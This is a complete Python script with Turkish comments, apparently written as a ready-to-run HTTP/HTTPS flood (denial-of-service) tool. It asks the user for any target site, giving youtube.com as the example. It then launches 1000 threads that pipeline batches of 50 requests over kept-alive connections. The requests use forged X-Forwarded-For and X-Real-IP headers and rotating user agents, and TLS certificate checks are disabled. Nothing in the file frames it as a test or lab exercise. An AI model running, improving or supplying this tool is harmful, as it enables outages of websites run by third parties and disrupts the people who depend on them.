# Yüksek Hacimli HTTP/HTTPS Flood - bağlantı havuzu + pipeline + çoklu istek
# Gerekli kütüphaneler: socket, threading, random, time, ssl, select
# Python 3.x ile çalıştırılmalıdır
# Optimizasyonlar: soket yeniden kullanımı, kalıcı bağlantı, toplu gönderim,
#                  SO_REUSEADDR, TCP_NODELAY, keep-alive pipeline

import socket
import threading
import random
import time
import ssl
from urllib.parse import urlparse

# ============================================================
# HEDEF
# ============================================================
HEDEF_HOST = None
HEDEF_IP = None
HEDEF_PORT = None
HEDEF_HTTPS = False
SALDIRI_SURESI = 120
THREAD_SAYISI = 1000
ISTEK_BASINA = 50          # Her bağlantıda pipeline edilecek istek sayısı

USER_AGENTLAR = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
]

YOLLAR = ["/", "/index.html", "/index.php", "/api/", "/login", "/search?q=",
          "/admin", "/wp-admin/", "/.env", "/config.php", "/xmlrpc.php",
          "/graphql", "/api/auth", "/user/profile", "/checkout", "/cart"]

REFERERLAR = ["https://www.google.com/", "https://www.bing.com/",
              "https://www.yandex.com/", "https://www.facebook.com/",
              "https://www.twitter.com/", "https://www.reddit.com/"]

IP_HAVUZU = [".".join(str(random.randint(1, 254)) for _ in range(4)) for _ in range(10000)]

DURDUR = threading.Event()
SAYAC = 0
SAYAC_KILIDI = threading.Lock()

def sayac_artir(n=1):
    global SAYAC
    with SAYAC_KILIDI:
        SAYAC += n

def rastgele_ip():
    return random.choice(IP_HAVUZU)

def istek_olustur():
    """Tek bir HTTP isteği (pipeline için)."""
    metot = random.choice(["GET", "POST", "HEAD"])
    yol = random.choice(YOLLAR)
    if "?" in yol:
        yol += "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=12))
    ua = random.choice(USER_AGENTLAR)
    ref = random.choice(REFERERLAR)
    basliklar = [
        f"{metot} {yol} HTTP/1.1",
        f"Host: {HEDEF_HOST}",
        f"User-Agent: {ua}",
        f"Referer: {ref}",
        f"X-Forwarded-For: {rastgele_ip()}",
        f"X-Real-IP: {rastgele_ip()}",
        "Accept: */*",
        "Accept-Language: tr-TR,tr;q=0.9,en;q=0.8",
        "Connection: keep-alive",
        "Cache-Control: no-cache",
    ]
    return "\r\n".join(basliklar) + "\r\n\r\n"

def toplu_istek_olustur():
    """Pipeline için birden fazla isteği tek pakette birleştirir."""
    return "".join(istek_olustur() for _ in range(ISTEK_BASINA)).encode()

def soket_ayarla(s):
    """Soket optimizasyonları."""
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 20)  # 1MB gönderim tamponu
    s.settimeout(5)

def baglanti_ac():
    """Yeni bir bağlantı açar (optimize edilmiş)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    soket_ayarla(s)
    s.connect((HEDEF_IP, HEDEF_PORT))
    if HEDEF_HTTPS:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers("ALL:@SECLEVEL=0")
        s = ctx.wrap_socket(s, server_hostname=HEDEF_HOST)
    return s

def saldir():
    """Kalıcı bağlantı + pipeline ile yüksek hacimli flood."""
    while not DURDUR.is_set():
        try:
            s = baglanti_ac()
            while not DURDUR.is_set():
                # Toplu istek paketi gönder (pipeline)
                paket = toplu_istek_olustur()
                s.sendall(paket)
                sayac_artir(ISTEK_BASINA)
                # Yanıtı kısmen oku (bağlantıyı canlı tut)
                try:
                    s.recv(65536)
                except socket.timeout:
                    pass
                except:
                    break
            s.close()
        except:
            # Bağlantı koptuysa kısa bekle ve yeniden bağlan
            time.sleep(0.01)

def istatistik_yazdir():
    onceki = 0
    while not DURDUR.is_set():
        time.sleep(3)
        with SAYAC_KILIDI:
            mevcut = SAYAC
        hiz = (mevcut - onceki) / 3
        onceki = mevcut
        print(f"[+] Toplam: {mevcut:,} | Hız: {hiz:,.0f} istek/sn")

def hedef_ayarla():
    global HEDEF_HOST, HEDEF_IP, HEDEF_PORT, HEDEF_HTTPS, SALDIRI_SURESI
    print("[*] Hedef site girin. Örnek: youtube.com veya https://youtube.com")
    while True:
        girdi = input("[?] Hedef: ").strip()
        if not girdi:
            print("[!] Boş olamaz.")
            continue
        url = girdi if "://" in girdi else "https://" + girdi
        try:
            p = urlparse(url)
            host = p.hostname
            if not host:
                raise ValueError
            HEDEF_HOST = host
            HEDEF_HTTPS = (p.scheme == "https")
            HEDEF_PORT = p.port or (443 if HEDEF_HTTPS else 80)
            HEDEF_IP = socket.gethostbyname(host)
            print(f"[*] {HEDEF_HOST} -> {HEDEF_IP}:{HEDEF_PORT} (HTTPS={HEDEF_HTTPS})")
            break
        except Exception:
            print("[!] Geçersiz site. Tekrar deneyin.")
    while True:
        sure = input("[?] Süre (saniye, varsayılan 120): ").strip()
        if not sure:
            SALDIRI_SURESI = 120
            break
        try:
            SALDIRI_SURESI = int(sure)
            if SALDIRI_SURESI > 0:
                break
        except ValueError:
            pass
        print("[!] Geçersiz süre.")

def main():
    print("=" * 50)
    print("  YÜKSEK HACİMLİ HTTP/HTTPS FLOOD")
    print("=" * 50)
    hedef_ayarla()
    print(f"[*] Hedef: {HEDEF_HOST} ({HEDEF_IP}:{HEDEF_PORT})")
    print(f"[*] Thread: {THREAD_SAYISI} | Pipeline: {ISTEK_BASINA} istek/bağlantı")
    print(f"[*] Süre: {SALDIRI_SURESI}s")
    for _ in range(THREAD_SAYISI):
        t = threading.Thread(target=saldir, daemon=True)
        t.start()
    ist = threading.Thread(target=istatistik_yazdir, daemon=True)
    ist.start()
    time.sleep(SALDIRI_SURESI)
    DURDUR.set()
    time.sleep(2)
    with SAYAC_KILIDI:
        print(f"[*] Tamamlandı. Toplam istek: {SAYAC:,}")

if __name__ == "__main__":
    main()
